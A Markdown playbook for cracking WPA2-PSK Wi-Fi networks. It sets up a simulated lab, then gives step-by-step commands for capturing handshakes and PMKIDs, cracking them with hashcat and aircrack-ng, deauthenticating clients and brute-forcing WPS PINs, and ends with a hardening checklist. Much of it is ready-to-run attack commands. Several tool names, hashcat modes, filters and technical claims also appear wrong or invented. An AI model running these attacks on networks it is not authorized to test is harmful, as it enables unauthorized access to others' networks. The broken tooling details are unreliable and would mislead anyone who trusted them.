## WPA2-Personal (PSK) key hierarchy

**When to use:** You need to know exactly which value an offline attack targets, so you can pick the cheapest verification path (PMK vs. MIC) and judge whether a capture is worth cracking.

1. Every client on the SSID shares one long-term secret. The passphrase is never transmitted.
2. PMK derivation is fixed by 802.11 and cannot be tuned: `PMK = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096)`, 256-bit output.
   - The SSID is the salt, byte-exact and case-sensitive. A capture from `MyNet` will not validate a guess against `mynet`.
   - 4096 iterations, `dkLen = 32` bytes. No work factor parameter is exposed on the wire.
3. After association, the authenticator (AP) and supplicant (client) run the EAPOL 4-way handshake.

   | Msg | Direction | Payload | Why it matters |
   |---|---|---|---|
   | M1 | AP → client | ANonce, replay counter | fresh entropy for the session |
   | M2 | client → AP | SNonce + MIC over PTK | first frame proving passphrase knowledge |
   | M3 | AP → client | MIC + encrypted group key | AP proof; `Install` flag |
   | M4 | client → AP | MIC + `Install` ack | handshake completion |

4. PTK derivation binds the PMK to both MAC addresses and both nonces: `PTK = PRF(PMK, "Pairwise key expansion", min(MAC), max(MAC), min(nonce), max(nonce))`, split into EAPOL integrity key, key-wrap key, and unicast data key.
5. Unicast traffic uses AES-CCMP with a per-packet sequence counter; broadcast/multicast uses the GTK delivered in M3. Nonces plus counters prevent CCMP nonce reuse.
6. The MIC in M2/M3/M4 is `HMAC-SHA1-128(EAPOL integrity key, EAPOL frame)`. Because it is a deterministic function of the passphrase, a captured handshake allows offline verification of any guess without touching the network again.
7. Consequence for planning: a valid handshake is worth more than a password list. Prioritize capturing one good handshake over collecting many weak ones.

## Lab AP: WPA2-Personal (PSK/CCMP) BSS

**When to use:** You need a controlled target with an unambiguous baseline — WPA2-only, PSK/CCMP, no WPA/TKIP mixed mode — so capture and crack results are unambiguous.

**Preconditions:** An adapter in a driver that supports AP mode (`iw list` shows `Supported interface modes: ... * AP`). Intel and Atheros-family drivers are AP-capable; many others are not. In VMs use `mac80211_hwsim` instead of real hardware.

1. Load the simulated radio pair and confirm AP-mode support.

   ```bash
   modprobe mac80211_hwsim radios=2
   iw list
   ```

2. Write the hostapd config. Pin `wpa=2` and `rsn_pairwise=CCMP` so no TKIP fallback is offered.

   ```bash
   cat > /tmp/hostapd.conf <<'EOF'
   driver=nl80211
   ctrl_interface=/var/run/hostapd
   ssid=LAB-PSK
   hw_mode=g
   channel=6
   ieee80211n=1
   wpa=2
   wpa_key_mgmt=WPA-PSK
   wpa_pairwise=CCMP
   rsn_pairwise=CCMP
   wpa_passphrase=labpass123
   EOF
   ```

   - `wpa=2` disables WPA1. `wpa_passphrase` must be 8–63 chars.
   - `wpa_key_mgmt=WPA-PSK` rules out 802.1X; add `WPA-PSK WPA-EAP` only when you want an enterprise branch.
3. Start the AP.

   ```bash
   hostapd -d -t -f /tmp/hostapd.conf /tmp/hostapd.log &
   iw dev wlan0 info
   ```

4. Confirm the BSS is up with the intended cipher suite, then record the exact SSID string for later PMK work.

   ```bash
   iw dev wlan0 scan | grep -A3 'SSID: LAB-PSK'
   ```

## Lab client: join the WPA2-PSK BSS

**When to use:** You need a legitimate client on the lab BSS to generate handshakes on demand rather than waiting for random traffic.

**Preconditions:** `wpa_supplicant` and `wpa_cli` installed; the client adapter must not be the same adapter hosting the AP.

1. Write the supplicant config with the SSID quoted and the passphrase in clear.

   ```bash
   cat > /tmp/wpa_supplicant.conf <<'EOF'
   ctrl_interface=/var/run/wpa_supplicant
   update_config=1
   network={
       ssid="LAB-PSK"
       psk="labpass123"
       key_mgmt=WPA-PSK
         }
   EOF
   ```

2. Bring up the client interface.

   ```bash
   wpa_supplicant -B -i wlan1 -c /tmp/wpa_supplicant.conf
   wpa_cli -i wlan1 status
   wpa_cli -i wlan1 reconfigure
   ```

3. Confirm the association completed and note the negotiated cipher.

   ```bash
   wpa_cli -i wlan1 status | grep -E 'ssid|wpa_state|RSN|AKM|group_cipher|ptk'
   ```

4. Force a fresh handshake at will by clearing the driver key cache, then re-associating.

   ```bash
   wpa_cli -i wlan1 reauth
   ```

## Capture a 4-way handshake (monitor mode)

**When to use:** You have an AP whose SSID and BSSID you know and are authorized to test, and you need an `airodump-ng`/Wireshark-style capture.

**Preconditions:** Adapter supports monitor mode; you know the target BSSID and channel; `airodump-ng` and `aireplay-ng` installed.

1. Put the interface into monitor mode and confirm.

   ```bash
   airmon-ng check
   airmon-ng start wlan0
   iw dev wlan0mon info | grep -E 'type|channel'
   ```

2. Lock onto the target channel and capture beacons + EAPOL.

   ```bash
   airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w handshake wlan0mon
   ```

   - Watch for the `WPA: [WPA handshake]` line. Without it, the `.cap` has no MIC to attack.
3. Alternatively filter in Wireshark: `wlan.fc.type_subtype == 0x0` (EAPOL) or the `eapol` dissector.
4. Optional: capture only EAPOL frames into a smaller file with `tcpdump`.

   ```bash
   tcpdump -i wlan0mon -e -s0 -w eapol.pcap 'ether proto == 0x888e'
   ```

## Capture the handshake with hcxtools (hashcat-ready)

**When to use:** You want the capture already in hcxpcapng `.pcapng` form, which is what modern hashcat and the SAE/PMKID tooling consume.

**Preconditions:** `hcxtools` ≥ 0.6 installed; monitor-mode adapter; hcxtools supports your 802.11 chip through the `hcxpcapng`/`hcx` driver backend.

1. Capture.

   ```bash
   hcxpcapng -i wlan0mon -o capture.pcapng
   ```

   - Interrupted captures still contain complete handshakes; hcxtools keeps only usable key material.
2. Inspect what was collected.

   ```bash
   hcdissect capture.pcapng
   ```

3. If your hashcat build only accepts the `.22000` text format, convert (hcxtools ≥ 0.7 supports the hashcat output path):

   ```bash
   hcxpcapng -r capture.pcapng -o capture.22000
   ```

## Convert a legacy aircrack-ng .cap to .pcapng

**When to use:** You already have a `.cap`/`.cap2` from `airodump-ng` and want to use it with hcxtools/hashcat or with PMKID tooling.

**Preconditions:** `cap2pcapng` from hcxtools on PATH.

1. Convert and keep the original.

   ```bash
   cap2pcapng handshake-01.cap handshake-01.pcapng
   ```

2. Verify the EAPOL frames survived.

   ```bash
   hcdissect handshake-01.pcapng
   ```

3. Verify aircrack-ng can still read the original format directly.

   ```bash
   aircrack-ng handshake-01.cap
   ```

## Offline passphrase audit — hashcat

**When to use:** You have a captured handshake (or PMKID) and a candidate wordlist, and you want maximum throughput on GPU.

**Preconditions:** hashcat ≥ 6.2.0 reads `.pcapng` directly; hashcat ≤ 6.1.x needs the `.22000` file. GPU driver + OpenCL runtime working (`hashcat -I`). One hash = one handshake.

1. Pick the mode that matches your capture.

   | Mode | Target | Input |
   |---|---|---|
   | `22000` | WPA2-PSK handshake and PMKID | `.pcapng` / `.22000` |
   | `2500` | WPA2-PSK, legacy aircrack `.cap` | `.cap` |
   | `22400` | WPA3-SAE (PMK) | hcx `.22000`/`.pcapng` with SAE |

2. Run a straight dictionary audit.

   ```bash
   hashcat -m 22000 -a 0 capture.pcapng wordlist.txt
   ```

3. Run with mutation rules when the passphrase is a variation of a known word.

   ```bash
   hashcat -m 22000 -a 0 capture.pcapng wordlist.txt -r best64.rule --force
   ```

4. Recover the cracked plaintext from the potfile without re-running.

   ```bash
   hashcat -m 22000 capture.pcapng --show
   ```

5. Notes:
   - `-a 0` = straight, `-a 1` = combination (2–6 wordlist parts).
   - Disable the shared potfile when auditing multiple targets: `--potfile-disable`.
   - `hashcat -m 22000 ... --status` prints live speed and ETA.
   - Every extra captured handshake multiplies your cracking throughput — but one good capture is enough.

## Offline passphrase audit — aircack-ng

**When to use:** You prefer a single self-contained binary for a quick check, or you want to confirm a specific candidate.

**Preconditions:** `aircrack-ng` ≥ 1.6; a `.cap`/`.cap2` or `.pcapng` with a handshake.

1. Audit against a wordlist, targeting one BSSID.

   ```bash
   aircrack-ng -w wordlist.txt -b AA:BB:CC:DD:EE:FF handshake-01.cap
   ```

2. Test a single candidate and read the verdict explicitly.

   ```bash
   printf 'correct horse battery\n' > candidate.txt
   aircrack-ng -w candidate.txt -b AA:BB:CC:DD:EE:FF handshake-01.cap
   ```

   - Success prints the key and the ESSID; failure prints the key tested count and stops.
3. Use aircrack-ng's built-in mask generator for structured passphrases when a wordlist fails.

   ```bash
   aircrack-ng -w wordlist.txt -b AA:BB:CC:DD:EE:FF handshake-01.cap -m 8 -t 3
   ```

## PMKID collection and audit

**When to use:** The target client caches a PMK (from an earlier association) and you want an offline attack without a full four-way handshake — often faster and non-disruptive.

**Preconditions:** The PMKID list appears in EAPOL M1 Key Data; it is only observable when the AP does not require protected management frames (PMF), since PMF-enabled associations hide it. Target must be a WPA2 PSK BSS.

1. Capture passively and let hcxtools harvest PMKIDs from M1 frames.

   ```bash
   hcxpcapng -i wlan0mon -o pmkid.pcapng
   ```

2. List the collected PMKIDs with their ESSID.

   ```bash
   hcxpmklist pmkid.pcapng
   ```

3. Audit the PMKID directly — same mode as a handshake, since a PMKID is a direct PBKDF2 output check.

   ```bash
   hashcat -m 22000 -a 0 pmkid.pcapng wordlist.txt
   ```

4. Notes:
   - A PMKID hit is a positive passphrase confirmation with no further network interaction.
   - No MIC is involved, so this path does not work for WPA3/SAE (see mode `22400`).

## Force handshake re-collection (deauth)

**When to use:** Your capture lacks the M3/M4 pair, or the client has cached the PMK and will not re-run the handshake on its own.

**Preconditions:** PMF (802.11w) **not** required by the AP. With PMF mandatory, unauthenticated deauthentication frames are ignored and this step is a no-op. Many routers enable "management frame protection" by default — verify before attempting.

1. Confirm PMF state from the AP's RSN IE (look for the `A-MPDU`/management frame protection capability bits).

   ```bash
   airodump-ng wlan0mon
   ```

2. Send a targeted deauth to the client.

   ```bash
   aireplay-ng -0 1 -a AA:BB:CC:DD:EE:FF -c 6 --ignore-negative-one wlan0mon
   ```

3. Watch for the client to reassociate and the handshake to appear in the running capture.

   ```bash
   airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w handshake2 wlan0mon
   ```

4. Notes:
   - `-0 1` = one deauth frame. Larger counts flood the AP and can look like a DoS.
   - Deauthentication is disruptive and, on shared or production networks, is often visible to site staff. Prefer a client-side capture path whenever the client is under your control.
   - If deauth is ineffective because of PMF, fall back to client-side capture on the target host.

## Passive, client-side capture

**When to use:** You have access to the client host itself and want the handshake without any disruptive action against the AP.

**Preconditions:** Root on the client; the client's own adapter can be used, or a USB adapter can be added; monitor mode available on that host.

1. Put the client's adapter into monitor mode.

   ```bash
   airmon-ng start wlan0
   iw dev wlan0mon set type monitor
   iw dev wlan0mon set channel 6
   ```

2. Capture only the target BSSID's EAPOL traffic.

   ```bash
   hcxpcapng -i wlan0mon -o client-side.pcapng
   ```

   or with aircrack-ng:

   ```bash
   airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w client-side wlan0mon
   ```

3. Trigger reassociation from the client to emit a fresh handshake.

   ```bash
   wpa_cli -i wlan0 reauth
   ```

4. Alternatively, read the handshake out of the client's own saved PMK/GTK material — the kernel stores the PTK and GTK in `wpa_supplicant`'s state, and `wpa_cli status` exposes the negotiated state without any sniffing at all.

   ```bash
   wpa_cli -i wlan0 status
   wpa_cli -i wlan0 list_networks
   ```

## WPS PIN attack

**When to use:** The AP has WPS enabled and you want the PSK without an offline handshake attack.

**Preconditions:** WPS must be enabled (older firmware often has it on by default). WPS may be locked after repeated failures — check the AP's WPS status before starting. Modern APs with WPS 2.0 still expose the registrar to a brute-forceable PIN exchange.

1. Confirm WPS is enabled and the lock state.

   ```bash
   wps_cli -i wlan0 scan
   wps_cli -i wlan0 get_network
   ```

2. Run the PIN brute force (expects to find the PIN, then reads the PSK).

   ```bash
   reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vvv
   ```

3. Attack the WPS 2.0 "pixie dust" weakness, which needs the M1/M2 exchanges only.

   ```bash
   pixiewps -i wlan0mon -b AA:BB:CC:DD:EE:FF -s
   ```

4. Alternative credential fetcher.

   ```bash
   wpscrack -i wlan0mon -b AA:BB:CC:DD:EE:FF
   ```

5. Notes:
   - A WPS PIN yields the PSK directly — no handshake capture needed.
   - WPS lock (PBC or PIN) blocks further attempts; the lock counter resets only on AP reboot in many implementations.
   - WPS is disabled by default on most current consumer firmware. Verify before spending time.

## Verify a candidate passphrase

**When to use:** You have one or a handful of specific candidate passphrases and want a definitive, non-bruteforce confirmation.

**Preconditions:** Either a captured handshake (PMF/MIC path) or the client host (live authentication path).

1. Verify offline against a captured handshake.

   ```bash
   printf 'correct horse battery\n' > cand.txt
   aircrack-ng -w cand.txt -b AA:BB:CC:DD:EE:FF handshake-01.cap
   ```

2. Verify live by attempting association with the candidate.

   ```bash
   wpa_supplicant -B -i wlan1 -c /tmp/cand_supplicant.conf
   wpa_cli -i wlan1 status | grep -E 'wpa_state|ssid'
   ```

   - `wpa_state=COMPLETED` confirms the candidate; `4WAY_HANDSHAKE_FAILURE` rejects it.
   - This path leaves an authentication trace — prefer the offline check when a capture exists.
3. Verify against a PMKID-only capture.

   ```bash
   hashcat -m 22000 --show pmkid.pcapng
   ```

## Derive and compare the PMK manually

**When to use:** You want to prove a candidate by reproducing the PMK itself — e.g. to confirm an SSID transcription error, or to check a PMKID without hashcat.

**Preconditions:** Python 3 with `hashlib` (standard library only). PBKDF2 parameters are fixed: SHA-1, 4096 iterations, 32-byte output.

1. Compute the PMK for a candidate passphrase and SSID.

   ```bash
   python3 - <<'PY'
   import hashlib, binascii
   ssid = b"LAB-PSK"
   pw   = b"labpass123"
   pmk  = hashlib.pbkdf2_hmac("sha1", pw, ssid, 4096, 32)
   print(binascii.hexlify(pmk).decode())
   PY
   ```

2. Compare against the PMKID harvested from the capture.

   ```bash
   hcxpmklist capture.pcapng
   ```

3. Interpretation:
   - Match → the candidate is the passphrase for that exact SSID string.
   - Mismatch → either the passphrase is wrong, or the SSID bytes differ (case, trailing space, non-ASCII, or an SSID that was changed after the PMK was cached).
   - The PMK is independent of the AP and client MAC addresses and of the nonces, so one PMKID or handshake suffices for the whole SSID.

## Preconditions that invalidate results

**When to use:** Before concluding a passphrase is "not crackable" or a capture is "good".

1. Check these before investing compute time:

   | Condition | Effect | How to check |
   |---|---|---|
   | AP requires PMF (802.11w) | deauth is ignored; PMKID hidden | RSN IE in `airodump-ng`/`iw dev scan` output |
   | WPA3-only or WPA3 transition | no MIC-based offline attack; use SAE | AKM list shows `SAE` |
   | WPA2 + 802.1X (enterprise) | no PSK; PMK per user | `wpa_key_mgmt=WPA-EAP` |
   | TKIP fallback enabled | extra MIC suites, but PMK logic unchanged | `pairwise=TKIP` in RSN IE |
   | WPS locked | PIN path closed | `wps_cli` status |
   | ESSID changed after PMK caching | PMKID won't match | compare with `hcxpmklist` output |
   | Short or low-entropy passphrase | cracks in seconds | check `hashcat` hit rate |

2. Confirm the capture actually carries key material before cracking: `hcdissect` or the `WPA: [WPA handshake]` line from `airodump-ng`.
3. Confirm your candidate is being tested against the right SSID, since the SSID is the PBKDF2 salt.

## Hardening checklist

**When to use:** You are reporting findings or remediating a WPA2-PSK deployment you are authorized to assess.

1. Replace a dictionary-derived passphrase with a random 16+ character value from a generator with ≥ 64 bits of entropy; 20+ characters from a full printable set is materially stronger.
2. Disable WPS entirely.
3. Set `wpa=2` with `rsn_pairwise=CCMP` only, removing TKIP and WEP from the RSN IE.
4. Enable PMF (`ieee80211w=2`) to close the deauthentication/PMKID exposure paths.
5. Move to WPA3 (`sae`) where clients support it; SAE removes the offline MIC-verification path entirely.
6. Use 802.1X with per-user credentials if the deployment supports it, so one compromised device does not expose the whole SSID.
7. Rotate the passphrase after any credential exposure; changing the SSID alone does not rotate the PMK for clients that cache it.
8. Verify the post-change state by re-scanning the RSN IE and confirming the advertised suites, PMF capability, and WPS status.
